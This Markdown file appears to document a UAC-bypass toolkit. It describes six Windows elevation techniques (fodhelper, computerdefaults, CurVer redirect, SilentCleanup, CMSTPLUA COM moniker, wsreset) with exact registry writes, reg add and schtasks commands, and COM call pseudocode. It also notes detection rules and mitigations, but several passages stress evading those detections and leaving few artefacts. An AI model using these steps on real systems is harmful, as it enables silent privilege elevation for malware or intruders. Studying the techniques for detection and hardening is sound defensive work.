# Methods

Every technique below assumes:

- the current user is a member of the local `Administrators` group
- UAC is enabled with a filtered token (medium integrity)
- the process runs in the interactive session, not Session 0

UAC is explicitly **not** a security boundary (Microsoft's own position, repeated
since 2008). Auto-elevation exists so administrators are not prompted for
things Windows considers routine; each technique below abuses the assumption
that whatever an auto-elevated binary resolves from user-writable state must be
trustworthy.

---

## 1. `fodhelper.exe` — ms-settings verb hijack

**Class:** registry / shell verb
**Works from:** Windows 10 10240 and later (still live on current Windows 11)

`fodhelper.exe` (Features on Demand) is launched from the Start menu and carries
`autoElevate="true"` in its manifest. When it starts, it resolves the
`ms-settings` ProgID through `HKCU\Software\Classes` first, and `HKCU` is
writable by the medium-integrity user.

```
HKCU\Software\Classes\ms-settings\Shell\Open\command
    (Default)        = <payload command line>
    DelegateExecute  = ""            ; empty REG_SZ, not absent
```

The empty `DelegateExecute` value is the important part: it makes
`ShellExecuteEx` take the verb path, and the `command` key is then read for the
command line. Windows does not verify the command's signature, path or owner.

Trigger: `fodhelper.exe`, no arguments.

**Artefacts:** the two registry values above, plus a visible `fodhelper` process
for a fraction of a second.
**Detection:** Sigma rule `registry_set_bypass_uac_using_fodhelper`; anything
writing `HKCU\Software\Classes\ms-settings\Shell\Open\command` is a loud signal,
because legitimate installers write to `HKLM`.

**Fixed by:** setting UAC to Always Notify. The pattern is otherwise unfixed on
every current build.

---

## 2. `computerdefaults.exe` — same verb, second host

**Class:** registry / shell verb
**Works from:** Windows 10 17134 and later

`computerdefaults.exe` is the Settings "Default apps" shim, also
`autoElevate`. It reads the identical `ms-settings\Shell\Open\command` key. It
exists as a separate method here because the two binaries do not always behave
identically:

- on builds where `fodhelper.exe` has been removed or restricted by policy,
  `computerdefaults.exe` is usually still present
- the trigger window and process lifetime differ, which matters when an EDR
  kills the parent quickly

The plant is identical; only the trigger changes.

---

## 3. `CurVer` redirect — avoid the command key entirely

**Class:** registry / COM association
**Works from:** Windows 10 10240 and later

Hardening that only watches `ms-settings\Shell\Open\command` misses this. The
technique redirects the ProgID itself:

```
HKCU\Software\Classes\.uakx\Shell\Open\command
    (Default) = <payload>

HKCU\Software\Classes\ms-settings
    CurVer    = ".uakx"
```

`fodhelper.exe` resolves `ms-settings`, reads `CurVer`, follows it to the
`.uakx` ProgID, and executes the command registered for that extension's `open`
verb. The `ms-settings\Shell\Open\command` key is never created, so detection
written against method 1 sees nothing.

`CurVer` is a legitimate COM mechanism (versioned ProgIDs use it constantly),
which is why it is not simply removed from the resolution path.

**Cleanup matters here:** the extension key and the `CurVer` value both need
removing. The kit records the previous `CurVer` value, if any, and restores it.

---

## 4. `SilentCleanup` — scheduled task + environment expansion

**Class:** scheduled task / environment variable
**Works from:** Windows 8.1 and later
**Always Notify compatible**

The task `\Microsoft\Windows\DiskCleanup\SilentCleanup` is registered with
`RunLevel = Highest`. It launches roughly:

```
%windir%\system32\cleanmgr.exe /autoclean /d C:
```

The `%windir%` expansion happens **at task execution time**, and the task
inherits the *user's* environment block, not the machine's. So:

```
reg add "HKCU\Environment" /v windir /d "cmd.exe /c <payload> & rem " /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

The trailing `& rem ` swallows the `/system32\cleanmgr.exe /autoclean /d C:`
tail the task appends. On some builds the task quotes the expanded path, in
which case the payload must end with a `"` instead — the kit retries with that
variant automatically.

This one is special because it is **not** affected by Always Notify. It also
does not touch the shell verb namespace at all, so the ms-settings detections
are blind to it.

**Failure mode to know about:** if the run dies between setting and restoring
`HKCU\Environment\windir`, `%windir%` now expands to a command line for every
new process in that user's session. Login scripts, installers and the shell
itself start misbehaving. Fix:

```cmd
reg delete "HKCU\Environment" /v windir /f
```

then sign out and back in. The kit registers the undo before setting the value
precisely because of this.

---

## 5. `CMSTPLUA` / `ICMLuaUtil` — auto-elevated COM object

**Class:** COM elevation moniker
**Works from:** Windows 7 RTM and later
**Always Notify compatible**

Some COM objects are registered in `COMAutoApprovalList`. Asking for one with
the `Elevation:Administrator` moniker gets a server launched elevated **without
prompting**, because the object is on the auto-approval list.

`{3E5FC7F9-9A51-4367-9063-A120244FBEC7}` is the Connection Manager (CMSTP) UI
helper. Its `ICMLuaUtil` interface:

```
IID {6EDD6D74-C007-4E75-B76A-E5740995E24C}
  ...
  HRESULT ShellExec(LPCTSTR file, LPCTSTR params, LPCTSTR dir, ULONG mask, ULONG show)
```

`ShellExec` is a full process-creation primitive running at the server's
integrity. Bind the moniker, call `ShellExec`, done.

```
CoGetObject("Elevation:Administrator!new:{3E5FC7F9-...}",
            BIND_OPTS3{ dwClassContext = CLSCTX_LOCAL_SERVER },
            IID_ICMLuaUtil, &p)
p->lpVtbl->ShellExec(p, payload, args, dir, 0, 0);
```

The vtable index matters — `ShellExec` is slot 9 (after `QueryInterface`,
`AddRef`, `Release`, `SetRasCredentials`, `SetRasEntryProperties`,
`DeleteRasEntry`, `LaunchInfSection`, `LaunchInfSectionEx`,
`CreateLayerDirectory`). Getting it wrong calls the wrong function with a
mismatched signature, which is the usual reason a hand-rolled version crashes
instead of elevating.

**Why it is preferred:** no registry writes, no files on disk, no visible host
process. The only artefact is the elevated child itself.

**Requirements:** 64-bit process on 64-bit Windows. A 32-bit host cannot bind
this server. The kit checks and reports this rather than failing obscurely.

---

## 6. `wsreset.exe` — ms-store protocol handler

**Class:** protocol handler hijack
**Works from:** Windows 10 17763 and later

`wsreset.exe` is `autoElevate` and resets the Store cache by invoking the
`ms-store` protocol. If the per-user handler exists it is preferred over the
machine one:

```
HKCU\Software\Classes\ms-store\Shell\Open\command
    (Default)        = <payload>
    DelegateExecute  = ""
```

Same shell-verb mechanics as method 1, different host and different protocol.

**Caveat:** builds differ in whether `wsreset.exe` reaches the per-user handler
before the machine-wide one. Treat this as the experimental entry in the set:
when it works it is clean, when it does not it fails safely and still reports
honestly.

---

## Why none of these are CVEs

A CVE implies a specific defect that gets patched. These are architectural:
Windows *intends* auto-elevated binaries to run without a prompt, and it
*intends* `HKCU` to be user-writable. The intersection is the bug, and closing
it means either removing auto-elevation (breaks the UX Microsoft wants) or
validating every resolution path from user-writable state (they have been
doing this slowly, one binary at a time, for a decade).

That is also why the public catalogue — UACME — has to prune methods by build
number every release: the surface shrinks as individual binaries get hardened,
but it has never gone to zero.

## What Microsoft actually recommends

Use a standard user account. From a standard user token there is no
medium→high transition to abuse, and every technique in this file becomes a
local privilege escalation, which is a genuinely different (and much harder)
problem.

The second-best mitigation is **Always Notify**, which kills methods 1, 2, 3
and 6. It does not touch 4 or 5.

## References

- UACME method table — https://github.com/hfiref0x/UACME
- winscripting.blog — fileless UAC bypass with `fodhelper.exe`
- Enigma0x3 — Disk Cleanup / SilentCleanup bypass
- James Forshaw — environment variable abuse in scheduled tasks
- tyranidslair — `ICMLuaUtil` and the auto-approval list
- HackTricks — UAC page (current build notes for 24H2/25H2)
